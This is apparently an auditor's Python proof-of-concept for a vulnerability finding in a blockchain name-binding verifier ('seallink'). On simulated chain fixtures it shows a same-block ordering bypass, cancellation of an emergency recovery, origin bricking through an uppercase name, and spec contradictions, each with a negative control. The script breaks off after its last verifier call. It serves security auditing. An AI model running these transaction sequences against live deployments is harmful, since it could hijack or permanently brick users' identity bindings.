#!/usr/bin/env python3
"""PoC for F-19 (H3-04): 0x13 Voluntary Rebind Same-Block Ordering Bypass,
Non-NameStr Permanent Brick, & Class II Spec Contradictions.

Covers:
  (a) Class I HIGH (seallink_verifier.py:7358-7376, 7537-7559):
      Same-block u_1 = 0x13(B_2 -> B_3) preceding u_2 = Step-3(B_2) in block H
      bypasses awaiting_activation and ADMITS id/a3.
      Negative control: moving u_2 to block H+1 rejects u_1 and keeps id/a2.
  (b) Class I HIGH (seallink_verifier.py:7358-7376, 7537-7559):
      Same-block u_1 = 0x10(a4_id) preceding u_2 = Step-3(B_2) in block H
      cancels an active emergency 0x0c recovery and keeps id/a2.
      Negative control: moving u_2 to block H+1 denies 0x10 and promotes id/a4.
  (c) Class I HIGH (seallink_verifier.py:6931; SPEC-04:245):
      Valid-UTF-8 non-NameStr "ID/ALICE" b2_reg is promoted on-chain under
      name_recovery="none" (verified via enforce_schemas=False -> "ID/ALICE"),
      then permanently rejected by strict Draft 2020-12 schema validation
      (ORIGIN_STATUS_INCOMPLETE), irreversibly bricking the origin.
      Negative control: valid NameStr "id/alice" ADMITS under strict schemas.
  (d) Class II HIGH/MEDIUM spec contradictions:
      #1 Early link.origin == oid on B_2 at 749050 < 749144: Python aborts
         (aborted_b2_invalid, L5615, matching SPEC-04:238 vs :247 "no alien").
      #2 Same-policy SIGHASH_NONE (0x02) self-update on B_2 in (h_offer, h_13+D]:
         Python promotes id/a2 (L5592-5606, matching :247 vs :238 writer-verified),
         whereas cross-owner SIGHASH_NONE aborts (neg-control).
      #3 b2_nrec truncated before T_offer: Python fails closed
         ORIGIN_STATUS_INCOMPLETE via txs[T_offer] inspection (L7018-7048),
         contradicting literal SPEC-04:244 (iii) before :246 (v) (inert -> B_1).
      #5b first_error_height == cutoff boundary: Python enforces strict
         first_error_height > cutoff_h (L5550, matching SPEC-04:213 vs
         SPEC-04:264's "< cutoff" off-by-one): exact equality at cutoff fails
         closed (ORIGIN_STATUS_INCOMPLETE) while cutoff + 1 promotes cleanly.
"""

import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[5]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DER_SIG_ALL = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def h32(label: str) -> str:
    return sl.sha256(f"poc19:{label}".encode()).hex()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc19:{label}")
    pk33 = sl.compressed_pubkey(sk)
    pol = {"kind": "key", "pk": pk33}
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "spk": sl.compile_script_policy(pol)[0].hex(),
        "pol": pol,
    }


def make_chain(tip_h: int = 751000, now: int = 1770000000, span: int = 3500) -> dict:
    blks = {bh(h): h for h in range(tip_h - span, tip_h + 1)}
    bts = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - span, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": bts,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - span + 10),
                "block_time": bts[str(tip_h - span + 10)],
                "confirmed_height": tip_h - span + 10,
                "outputs": {"0": {"script_pubkey_hex": fk["spk"], "value_sat": 1000000}},
            }
        },
        "_ftx": ftx,
        "_fk": fk,
    }


def w_input(ch: dict, ptx: str | None = None, pv: int = 0, ki: dict | None = None, sh: int = 0x01) -> dict:
    ptx = ptx or ch["_ftx"]
    ki = ki or ch["_fk"]
    return sv.make_segwit_input(
        ptx, pv, sighash=sh, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["spk"]
    )


def add_tx(
    ch: dict,
    txid: str,
    height: int,
    outs: dict,
    inputs: list | None = None,
    opret: str | None = None,
    ver: int | None = None,
) -> None:
    o = copy.deepcopy(outs)
    if opret is not None and "0" not in o:
        o["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
    tx = {
        "block_hash": bh(height),
        "block_time": ch["block_times"][str(height)],
        "confirmed_height": height,
        "inputs": inputs if inputs is not None else [w_input(ch)],
        "outputs": o,
    }
    if ver is not None:
        tx["version"] = ver
    ch["txs"][txid] = tx


def add_name(
    ch: dict,
    name: str,
    reg: dict,
    pol: dict,
    val: dict,
    fh: int = 748000,
    uh: int = 748100,
    extras: list | None = None,
) -> dict:
    rec = sv.make_name_history(
        name,
        reg,
        pol,
        val,
        first_height=fh,
        update_height=uh,
        extra_updates=extras,
        firstupdate_self_funded=True,
    )
    for u in rec["updates"]:
        u["block_hash"] = bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec
    return rec


def to_cv(ch: dict) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    ki_o, ki_c = kp("iss-o"), kp("iss-c")
    kbs, kss, kd, ka = kp("bs"), kp("ss"), kp("disp"), kp("arb")
    kb1, kb2, kb3, kb4, kb_other = kp("a1"), kp("a2"), kp("a3"), kp("a4"), kp("other")

    both_pol = {
        "kind": "branch",
        "template": "both_of_2",
        "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"]),
    }
    both_spk, both_ws = sl.compile_script_policy(both_pol)

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_rpin = {
        "name": "id/reg",
        "owner_policy": ki_o["pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_c["xonly"]]},
    }
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin])

    # Shared base fixture for (a), (b), and (d)
    bs_tx, ss_tx, rcs_tx = h32("bs"), h32("ss"), h32("rcs")
    ch4 = make_chain(tip_h=751000)
    add_name(ch4, "id/reg", iss_reg, ki_o["pol"], {"link": {"cred": ki_c["xonly"]}}, fh=748000, uh=748100)
    for txid_s, spk_s in [(bs_tx, kbs["spk"]), (ss_tx, kss["spk"]), (rcs_tx, both_spk.hex())]:
        add_tx(ch4, txid_s, 748200, {"0": {"script_pubkey_hex": spk_s, "value_sat": 1000}})

    orig4_p = {
        "binding_seal": {"script_policy": kbs["pol"], "txid": bs_tx, "vout": 0},
        "claims": {"intended_name": "id/a1", "intended_owner_policy": kb1["pol"]},
        "genesis": GENESIS,
        "issuer": iss_rpin,
        "name_recovery": {
            "mode": "dual_party_delayed",
            "disposer_pk": kd["pk33"],
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "recovery_seal": {"script_policy": both_pol, "txid": rcs_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": h32("req4"),
        "status_seal": {"script_policy": kss["pol"], "txid": ss_tx, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig4_env = sl.sign_envelope(orig4_p, [ki_c["sk"]])
    oid4 = sl.object_id(orig4_p)
    orig4_atx = h32("o4atx")
    add_tx(ch4, orig4_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig4_env)).hex())

    a1_reg = {"txid": h32("a1-fu"), "vout": 0}
    a1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/a1",
        "network": "main",
        "origin_id": oid4,
        "owner_policy": kb1["pol"],
        "registration": a1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    a1_id = sl.object_id(a1_obj)
    bind4_tx = h32("b4tx")
    ch4["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = bind4_tx
    add_tx(
        ch4,
        bind4_tx,
        748500,
        {},
        inputs=[w_input(ch4, bs_tx, 0, kbs)],
        opret=sl.encode_opreturn(0x0c, a1_id, reg_txid_hex=a1_reg["txid"], reg_vout=0).hex(),
    )

    a2_reg = {"txid": h32("a2-fu"), "vout": 0}
    off2 = h32("off2")
    a3_reg = {"txid": h32("a3-fu"), "vout": 0}
    off3 = h32("off3")
    a2_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": off2, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/a2",
        "network": "main",
        "origin_id": oid4,
        "owner_policy": kb2["pol"],
        "registration": a2_reg,
        "seq": 2,
        "supersedes_binding_id": a1_id,
        "type": "seallink-name-binding/1",
    }
    a2_id = sl.object_id(a2_obj)
    a3_obj = {
        "binding_mode": "voluntary",
        "consent_outpoint": {"txid": off3, "vout": 1},
        "delay_blocks": 144,
        "genesis": GENESIS,
        "name": "id/a3",
        "network": "main",
        "origin_id": oid4,
        "owner_policy": kb3["pol"],
        "registration": a3_reg,
        "seq": 3,
        "supersedes_binding_id": a2_id,
        "type": "seallink-name-binding/1",
    }
    a3_id = sl.object_id(a3_obj)

    tx13_1 = h32("tx13-1")
    f13_1 = sl.encode_opreturn(0x13, a2_id, b2_reg_txid_hex=a2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    a1_rec = add_name(
        ch4,
        "id/a1",
        a1_reg,
        kb1["pol"],
        {"link": {"origin": oid4}},
        fh=748400,
        uh=748600,
        extras=[{"txid": tx13_1, "confirmed_height": 749000, "value": {}, "opreturn_hex": f13_1}],
    )
    a3_rec = add_name(
        ch4,
        "id/a3",
        a3_reg,
        kb3["pol"],
        {},
        fh=748700,
        uh=748800,
        extras=[
            {"txid": off3, "confirmed_height": 748900, "value": {}},
            {"txid": h32("a3-s3"), "confirmed_height": 749350, "value": {"link": {"origin": oid4}}},
        ],
    )
    add_tx(ch4, off3, 748900, {"1": {"script_pubkey_hex": kb3["spk"], "value_sat": 1000}}, inputs=[w_input(ch4, a3_rec["updates"][1]["txid"], 0, kb3)], ver=0x7100)

    # ------------------------------------------------------------------
    # (a) Same-block u_1 = 0x13(B_2 -> B_3) before u_2 = Step-3 -> ADMITS id/a3
    # ------------------------------------------------------------------
    ch_a = copy.deepcopy(ch4)
    tx13_2 = h32("tx13-2")
    f13_2 = sl.encode_opreturn(0x13, a3_id, b2_reg_txid_hex=a3_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
    a2_rec_a = add_name(
        ch_a,
        "id/a2",
        a2_reg,
        kb2["pol"],
        {},
        fh=748700,
        uh=748800,
        extras=[
            {"txid": off2, "confirmed_height": 748900, "value": {}},
            {"txid": tx13_2, "confirmed_height": 749150, "value": {}, "opreturn_hex": f13_2},
            {"txid": h32("a2-s3-after"), "confirmed_height": 749150, "value": {"link": {"origin": oid4}}},
        ],
    )
    add_tx(ch_a, off2, 748900, {"1": {"script_pubkey_hex": kb2["spk"], "value_sat": 1000}}, inputs=[w_input(ch_a, a2_rec_a["updates"][1]["txid"], 0, kb2)], ver=0x7100)
    add_tx(ch_a, tx13_1, 749000, {}, inputs=[w_input(ch_a, a1_rec["updates"][1]["txid"], 0, kb1), w_input(ch_a, off2, 1, kb2)], opret=f13_1, ver=0x7100)
    add_tx(ch_a, tx13_2, 749150, {}, inputs=[w_input(ch_a, off2, 0, kb2), w_input(ch_a, off3, 1, kb3)], opret=f13_2, ver=0x7100)

    ob_a = {
        "origin": orig4_env,
        "origin_anchor_txid": orig4_atx,
        "name_binding_txid": bind4_tx,
        "voluntary_rebind_bindings": [a2_obj, a3_obj],
    }

    st_a_exp, err_a_exp = v.verify_origin_and_status(ob_a, to_cv(ch_a))
    print(f"(a) EXPLOIT  (same-block u_1=0x13 before u_2=Step-3 at 749150): err={err_a_exp}, binding={st_a_exp['binding']['name'] if st_a_exp else None}")
    assert err_a_exp is None and st_a_exp["binding"]["name"] == "id/a3"

    ch_a_neg = copy.deepcopy(ch_a)
    ch_a_neg["names"]["id/a2"]["updates"][-1]["confirmed_height"] = 749151
    ch_a_neg["names"]["id/a2"]["updates"][-1]["block_hash"] = bh(749151)
    ch_a_neg["names"]["id/a2"]["updates"][-1]["block_time"] = ch_a_neg["block_times"]["749151"]
    st_a_neg, err_a_neg = v.verify_origin_and_status(ob_a, to_cv(ch_a_neg))
    print(f"(a) NEG_CTRL (u_2=Step-3 at next block 749151 -> u_1 rejected): err={err_a_neg}, binding={st_a_neg['binding']['name'] if st_a_neg else None}")
    assert err_a_neg is None and st_a_neg["binding"]["name"] == "id/a2"

    # ------------------------------------------------------------------
    # (b) Same-block u_1 = 0x10(a4_id) before u_2 = Step-3 cancels emergency 0x0c
    # ------------------------------------------------------------------
    ch_b = copy.deepcopy(ch_a)
    a4_reg = {"txid": h32("a4-fu"), "vout": 0}
    add_name(ch_b, "id/a4", a4_reg, kb4["pol"], {"link": {"origin": oid4}}, fh=749100, uh=749120)
    a4_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/a4",
        "network": "main",
        "next_recovery_policy": both_pol,
        "next_recovery_vout": 1,
        "origin_id": oid4,
        "owner_policy": kb4["pol"],
        "registration": a4_reg,
        "seq": 3,
        "supersedes_binding_id": a2_id,
        "type": "seallink-name-binding/1",
    }
    a4_id = sl.object_id(a4_obj)
    rec4_tx = h32("rec4-tx")
    ch_b["txs"][rcs_tx]["outputs"]["0"]["spent_by_txid"] = rec4_tx
    rec4_in = {
        "prev_txid": rcs_tx,
        "prev_vout": 0,
        "script_sig_hex": "",
        "witness": ["", DER_SIG_ALL, DER_SIG_ALL, both_ws.hex()],
        "prevout_script_pubkey_hex": both_spk.hex(),
    }
    add_tx(
        ch_b,
        rec4_tx,
        749145,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[rec4_in],
        opret=sl.encode_opreturn(0x0c, a4_id, reg_txid_hex=a4_reg["txid"], reg_vout=0).hex(),
    )
    add_name(
        ch_b,
        "id/a2",
        a2_reg,
        kb2["pol"],
        {},
        fh=748700,
        uh=748800,
        extras=[
            {"txid": off2, "confirmed_height": 748900, "value": {}},
            {"txid": h32("a2-0x10-before-s3"), "confirmed_height": 749150, "value": {}, "opreturn_hex": sl.encode_opreturn(0x10, a4_id).hex()},
            {"txid": h32("a2-s3-after-10"), "confirmed_height": 749150, "value": {"link": {"origin": oid4}}},
        ],
    )
    ob_b = {
        "origin": orig4_env,
        "origin_anchor_txid": orig4_atx,
        "name_binding_txid": bind4_tx,
        "voluntary_rebind_bindings": [a2_obj],
        "recovery_bindings": [a4_obj],
    }

    st_b_exp, err_b_exp = v.verify_origin_and_status(ob_b, to_cv(ch_b))
    print(f"(b) EXPLOIT  (same-block u_1=0x10 before u_2=Step-3 cancels 0x0c): err={err_b_exp}, binding={st_b_exp['binding']['name'] if st_b_exp else None}")
    assert err_b_exp is None and st_b_exp["binding"]["name"] == "id/a2"

    ch_b_neg = copy.deepcopy(ch_b)
    ch_b_neg["names"]["id/a2"]["updates"][-1]["confirmed_height"] = 749151
    ch_b_neg["names"]["id/a2"]["updates"][-1]["block_hash"] = bh(749151)
    ch_b_neg["names"]["id/a2"]["updates"][-1]["block_time"] = ch_b_neg["block_times"]["749151"]
    st_b_neg, err_b_neg = v.verify_origin_and_status(ob_b, to_cv(ch_b_neg))
    print(f"(b) NEG_CTRL (u_2=Step-3 at next block 749151 -> 0x0c promotes a4): err={err_b_neg}, binding={st_b_neg['binding']['name'] if st_b_neg else None}")
    assert err_b_neg is None and st_b_neg["binding"]["name"] == "id/a4"

    # ------------------------------------------------------------------
    # (c) Valid-UTF-8 non-NameStr "ID/ALICE" b2_reg bricks name_recovery="none"
    # ------------------------------------------------------------------
    def run_namestr_case(target_name: str, tag: str) -> tuple[tuple, tuple]:
        ch_c = make_chain(tip_h=751000)
        add_name(ch_c, "id/reg", iss_reg, ki_o["pol"], {"link": {"cred": ki_c["xonly"]}}, fh=748000, uh=748100)
        add_tx(ch_c, bs_tx, 748200, {"0": {"script_pubkey_hex": kbs["spk"], "value_sat": 1000}})
        add_tx(ch_c, ss_tx, 748200, {"0": {"script_pubkey_hex": kss["spk"], "value_sat": 1000}})
        orig_c_p = {
            "binding_seal": {"script_policy": kbs["pol"], "txid": bs_tx, "vout": 0},
            "claims": {"intended_name": "id/n1", "intended_owner_policy": kb1["pol"]},
            "genesis": GENESIS,
            "issuer": iss_rpin,
            "name_recovery": {"mode": "none"},
            "network": "main",
            "origin_class": "agent",
            "request_sha256": h32(f"req-c-{tag}"),
            "status_seal": {"script_policy": kss["pol"], "txid": ss_tx, "vout": 0},
            "subject_initial_key": kb1["xonly"],
            "type": "seallink-origin/1",
        }
        orig_c_env = sl.sign_envelope(orig_c_p, [ki_c["sk"]])
        oid_c = sl.object_id(orig_c_p)
        orig_c_atx = h32(f"oc-atx-{tag}")
        add_tx(ch_c, orig_c_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_c_env)).hex())
        n1_reg = {"txid": h32(f"n1-fu-{tag}"), "vout": 0}
        n1_obj = {
            "binding_mode": "initial",
            "genesis": GENESIS,
            "name": "id/n1",
            "network": "main",
            "origin_id": oid_c,
            "owner_policy": kb1["pol"],
            "registration": n1_reg,
            "seq": 1,
            "type": "seallink-name-binding/1",
        }
        n1_id = sl.object_id(n1_obj)
        bind_c_tx = h32(f"bc-tx-{tag}")
        ch_c["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = bind_c_tx
        add_tx(
            ch_c,
            bind_c_tx,
            748500,
            {},
            inputs=[w_input(ch_c, bs_tx, 0, kbs)],
            opret=sl.encode_opreturn(0x0c, n1_id, reg_txid_hex=n1_reg["txid"], reg_vout=0).hex(),
        )
        t_reg = {"txid": h32(f"t-fu-{tag}"), "vout": 0}
        off_t = h32(f"off-t-{tag}")
        b2_obj = {
            "binding_mode": "voluntary",
            "consent_outpoint": {"txid": off_t, "vout": 1},
            "delay_blocks": 144,
            "genesis": GENESIS,
            "name": target_name,
            "network": "main",
            "origin_id": oid_c,
            "owner_policy": kb2["pol"],
            "registration": t_reg,
            "seq": 2,
            "supersedes_binding_id": n1_id,
            "type": "seallink-name-binding/1",
        }
        b2_id = sl.object_id(b2_obj)
        tx13_t = h32(f"tx13-t-{tag}")
        f13_t = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=t_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
        n1_rec = add_name(
            ch_c,
            "id/n1",
            n1_reg,
            kb1["pol"],
            {"link": {"origin": oid_c}},
            fh=748400,
            uh=748600,
            extras=[{"txid": tx13_t, "confirmed_height": 749000, "value": {}, "opreturn_hex": f13_t}],
        )
        t_rec = add_name(
            ch_c,
            target_name,
            t_reg,
            kb2["pol"],
            {},
            fh=748700,
            uh=748800,
            extras=[
                {"txid": off_t, "confirmed_height": 748900, "value": {}},
                {"txid": h32(f"t-s3-{tag}"), "confirmed_height": 749144, "value": {"link": {"origin": oid_c}}},
            ],
        )
        add_tx(ch_c, off_t, 748900, {"1": {"script_pubkey_hex": kb2["spk"], "value_sat": 1000}}, inputs=[w_input(ch_c, t_rec["updates"][1]["txid"], 0, kb2)], ver=0x7100)
        add_tx(ch_c, tx13_t, 749000, {}, inputs=[w_input(ch_c, n1_rec["updates"][1]["txid"], 0, kb1), w_input(ch_c, off_t, 1, kb2)], opret=f13_t, ver=0x7100)
        ob_c = {
            "origin": orig_c_env,
            "origin_anchor_txid": orig_c_atx,
            "name_binding_txid": bind_c_tx,
            "name_binding": n1_obj,
            "voluntary_rebind_bindings": [b2_obj],
        }
        res_strict = v.verify_origin_and_status(ob_c, to_cv(ch_c))
        v_nosch = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enforce_schemas=False)
        res_nosch = v_nosch.verify_origin_and_status(ob_c, to_cv(ch_c))
        return res_strict, res_nosch

    (st_c_exp, err_c_exp), (st_c_ns, err_c_ns) = run_namestr_case("ID/ALICE", "bad")
    print(f"(c) EXPLOIT  ('ID/ALICE' under mode='none' strict schema): err={err_c_exp}")
    print(f"(c) PROOF    ('ID/ALICE' promoted on-chain, enforce_schemas=False): err={err_c_ns}, binding={st_c_ns['binding']['name'] if st_c_ns else None}")
    assert st_c_exp is None and err_c_exp == "ORIGIN_STATUS_INCOMPLETE"
    assert err_c_ns is None and st_c_ns["binding"]["name"] == "ID/ALICE"

    (st_c_neg, err_c_neg), _ = run_namestr_case("id/alice", "good")
    print(f"(c) NEG_CTRL (valid NameStr 'id/alice' under mode='none' strict schema): err={err_c_neg}, binding={st_c_neg['binding']['name'] if st_c_neg else None}")
    assert err_c_neg is None and st_c_neg["binding"]["name"] == "id/alice"

    # ------------------------------------------------------------------
    # (d) Class II Spec Contradictions: #1, #2, #3, #5b
    # ------------------------------------------------------------------
    ob_d = {
        "origin": orig4_env,
        "origin_anchor_txid": orig4_atx,
        "name_binding_txid": bind4_tx,
        "name_binding": a1_obj,
        "voluntary_rebind_bindings": [a2_obj],
    }

    # #1: Early link.origin == oid4 at 749050 < 749144 -> Python aborts (L5615, SPEC-04:238 vs :247)
    ch_d1 = copy.deepcopy(ch4)
    a2_r1 = add_name(
        ch_d1,
        "id/a2",
        a2_reg,
        kb2["pol"],
        {},
        fh=748700,
        uh=748800,
        extras=[
            {"txid": off2, "confirmed_height": 748900, "value": {}},
            {"txid": h32("a2-early-orig"), "confirmed_height": 749050, "value": {"link": {"origin": oid4}}},
            {"txid": h32("a2-s3-d1"), "confirmed_height": 749144, "value": {"link": {"origin": oid4}}},
        ],
    )
    add_tx(ch_d1, off2, 748900, {"1": {"script_pubkey_hex": kb2["spk"], "value_sat": 1000}}, inputs=[w_input(ch_d1, a2_r1["updates"][1]["txid"], 0, kb2)], ver=0x7100)
    add_tx(ch_d1, tx13_1, 749000, {}, inputs=[w_input(ch_d1, a1_rec["updates"][1]["txid"], 0, kb1), w_input(ch_d1, off2, 1, kb2)], opret=f13_1, ver=0x7100)
    st_d1, err_d1 = v.verify_origin_and_status(ob_d, to_cv(ch_d1))
    print(f"(d#1) DIVERGENCE (early link.origin==oid at 749050 < 749144): err={err_d1}, binding={st_d1['binding']['name']}, outcome={st_d1['voluntary_rebind_events'][0]['outcome']}")
    assert err_d1 is None and st_d1["binding"]["name"] == "id/a1"
    assert st_d1["voluntary_rebind_events"][0]["outcome"] == "aborted_b2_invalid"

    # #1 neg-ctrl: no early link.origin; Step-3 only at maturity 749144 -> promotes id/a2
    ch_d1_neg = copy.deepcopy(ch4)
    a2_r1_neg = add_name(
        ch_d1_neg,
        "id/a2",
        a2_reg,
        kb2["pol"],
        {},
        fh=748700,
        uh=748800,
        extras=[
            {"txid": off2, "confirmed_height": 748900, "value": {}},
            {"txid": h32("a2-s3-d1n"), "confirmed_height": 749144, "value": {"link": {"origin": oid4}}},
        ],
    )
    add_tx(ch_d1_neg, off2, 748900, {"1": {"script_pubkey_hex": kb2["spk"], "value_sat": 1000}}, inputs=[w_input(ch_d1_neg, a2_r1_neg["updates"][1]["txid"], 0, kb2)], ver=0x7100)
    add_tx(ch_d1_neg, tx13_1, 749000, {}, inputs=[w_input(ch_d1_neg, a1_rec["updates"][1]["txid"], 0, kb1), w_input(ch_d1_neg, off2, 1, kb2)], opret=f13_1, ver=0x7100)
    st_d1_neg, err_d1_neg = v.verify_origin_and_status(ob_d, to_cv(ch_d1_neg))
    print(f"(d#1) NEG_CTRL   (Step-3 at maturity 749144 only): err={err_d1_neg}, binding={st_d1_neg['binding']['name']}")
    assert err_d1_neg is None and st_d1_neg["binding"]["name"] == "id/a2"

    # #2: Same-policy SIGHASH_NONE (0x02) self-update on B_2 in (h_offer, h_13+D] -> Python promotes id/a2 (L5592-5606, :247 vs :238)
    ch_d2 = copy.deepcopy(ch4)
    a2_r2 = add_name(
        ch_d2,
        "id/a2",
        a2_reg,
        kb2["pol"],
        {},
        fh=748700,
        uh=748800,
        extras=[
            {"txid": off2, "confirmed_height": 748900, "value": {}},
            {"txid": h32("a2-sighash-none"), "confirmed_height": 749050, "value": {}, "sighash_bytes": [0x02]},
            {"txid": h32("a2-s3-d2"), "confirmed_height": 749144, "value": {"link": {"origin": oid4}}},
        ],
    )
    add_tx(ch_d2, off2, 748900, {"1": {"script_pubkey_hex": kb2["spk"], "value_sat": 1000}}, inputs=[w_input(ch_d2, a2_r2["updates"][1]["txid"], 0, kb2)], ver=0x7100)
    add_tx(ch_d2, tx13_1, 749000, {}, inputs=[w_input(ch_d2, a1_rec["updates"][1]["txid"], 0, kb1), w_input(ch_d2, off2, 1, kb2)], opret=f13_1, ver=0x7100)
    st_d2, err_d2 = v.verify_origin_and_status(ob_d, to_cv(ch_d2))
    print(f"(d#2) DIVERGENCE (same-policy SIGHASH_NONE self-update in (h_offer,h_13+D]): err={err_d2}, binding={st_d2['binding']['name']}")
    assert err_d2 is None and st_d2["binding"]["name"] == "id/a2"

    # #2 neg-ctrl: cross-owner SIGHASH_NONE transfer on B_2 -> aborts (aborted_b2_invalid)
    ch_d2_neg = copy.deepcopy(ch_d2)
    ch_d2_neg["names"]["id/a2"]["updates"][3]["owner_policy"] = kb_other["pol"]
    ch_d2_neg["names"]["id/a2"]["updates"][3]["output_script_hex"] = sl.encode_name_output(
        "NAME_UPDATE", bytes.fromhex(kb_other["spk"]), name=b"id/a2", value=b"{}"
    ).hex()
    st_d2_neg, err_d2_neg = v.verify_origin_and_status(ob_d, to_cv(ch_d2_neg))
    print(f"(d#2) NEG_CTRL   (cross-owner SIGHASH_NONE transfer -> aborted): err={err_d2_neg}, binding={st_d2_neg['binding']['name']}, outcome={st_d2_neg['voluntary_rebind_events'][0]['outcome']}")
    assert err_d2_neg is None and st_d2_neg["binding"]["name"] == "id/a1"
    assert st_d2_neg["voluntary_rebind_events"][0]["outcome"] == "aborted_b2_invalid"

    # #3: b2_nrec truncated before T_offer (first_error_height=748850 < 748900)
    # Python inspects txs[T_offer] and fails closed ORIGIN_STATUS_INCOMPLETE (L7018-7048) vs literal SPEC-04:244 (iii) -> inert
    ch_d3 = copy.deepcopy(ch_d2)
    ch_d3["names"]["id/a2"]["updates"] = ch_d3["names"]["id/a2"]["updates"][:2]  # drop off2 from updates
    ch_d3["names"]["id/a2"]["history_truncated"] = True
    ch_d3["names"]["id/a2"]["first_error_height"] = 748850
    ch_d3["txs"][off2]["outputs"]["0"] = {
        "script_pubkey_hex": sl.encode_name_output("NAME_UPDATE", bytes.fromhex(kb2["spk"]), name=b"id/a2", value=b"{}").hex(),
        "value_sat": 1000,
    }
    st_d3, err_d3 = v.verify_origin_and_status(ob_d, to_cv(ch_d3))
    print(f"(d#3) DIVERGENCE (b2_nrec truncated before T_offer -> Python ORIGIN_STATUS_INCOMPLETE vs literal SPEC-04:244 inert): err={err_d3}")
    assert st_d3 is None and err_d3 == "ORIGIN_STATUS_INCOMPLETE"

    # #5b: first_error_height == cutoff boundary (L5550 enforces strict `>`, matching SPEC-04:213 vs SPEC-04:264 `< cutoff`)
    # Direct boundary check on _binding_history_ok_until:
    assert sv.Tier1Verifier._binding_history_ok_until({"history_truncated": True, "first_error_height": 749143}, 749143) is False
    assert sv.Tier1Verifier._binding_history_ok_until({"history_truncated": True, "first_error_height": 749144}, 749143) is True

    # End-to-end 0x13 cancel-window cutoff on superseded B_1 (h_promo=749144 => win_end = h_promo - 1 = 749143):
    # Under Python L5550 (first_error_height > cutoff_h), first_error_height == 749143 fails closed (ORIGIN_STATUS_INCOMPLETE),
    # whereas literal SPEC-04:264 ("< cutoff") would treat 749143 == cutoff as valid; 749144 (> 749143) promotes id/a2.
    ch_d5_b1_eq = copy.deepcopy(ch_d1_neg)
    ch_d5_b1_eq["names"]["id/a1"]["history_truncated"] = True
    ch_d5_b1_eq["names"]["id/a1"]["first_error_height"] = 749143  # == win_end cutoff
    st_d5_b1_eq, err_d5_b1_eq = v.verify_origin_and_status(ob_d, to_cv(ch_d5_b1_eq))

    ch_d5_b1_gt = copy.deepcopy(ch_d5_b1_eq)
    ch_d5_b1_gt["names"]["id/a1"]["first_error_height"] = 749144  # == win_end + 1
    st_d5_b1_gt, err_d5_b1_gt = v.verify_origin_and_status(ob_d, to_cv(ch_d5_b1_gt))
    print(
        f"(d#5b) B_1 win_end=749143 (0x13): eq_749143=({err_d5_b1_eq}, {st_d5_b1_eq['binding']['name'] if st_d5_b1_eq else None}) | "
        f"gt_749144=({err_d5_b1_gt}, {st_d5_b1_gt['binding']['name'] if st_d5_b1_gt else None})"
    )
    assert st_d5_b1_eq is None and err_d5_b1_eq == "ORIGIN_STATUS_INCOMPLETE"
    assert err_d5_b1_gt is None and st_d5_b1_gt["binding"]["name"] == "id/a2"

    # End-to-end B_2 cutoff at h_promo = 749144 evaluated at at_height = 749144 (before post-promotion tip):
    ch_d5_b2_eq = copy.deepcopy(ch_d1_neg)
    ch_d5_b2_eq["names"]["id/a2"]["history_truncated"] = True
    ch_d5_b2_eq["names"]["id/a2"]["first_error_height"] = 749144  # == h_promo cutoff
    st_d5_b2_eq, err_d5_b2_eq = v.verify_origin_and_status(ob_d, to_cv(ch_d5_b2_eq), at_height=749144)

